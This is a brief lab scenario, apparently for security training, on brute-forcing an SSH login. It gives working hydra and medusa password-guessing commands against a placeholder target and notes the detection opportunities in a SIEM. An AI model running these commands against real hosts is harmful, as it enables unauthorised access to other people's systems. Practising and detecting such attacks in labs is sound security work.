## 🔐 SSH Brute-force (Lab Scenario)

**📝 Description:**
This lab demonstrates a brute-force attack against an SSH service on a controlled target (e.g., honeypot or vulnerable VM).

**⚙️ Commands (Kali Linux):**

```bash
# Single user brute-force
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<lab-target-ip>

# Multiple users
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://<lab-target-ip>

# Alternative tool
medusa -h <lab-target-ip> -u root -P /usr/share/wordlists/rockyou.txt -M ssh
```

**🎯 Expected Outcome:**

* Possible successful login (weak credentials)
* Authentication logs generated
* Detection opportunities in SIEM

**🏷️ Type:** Credential Access
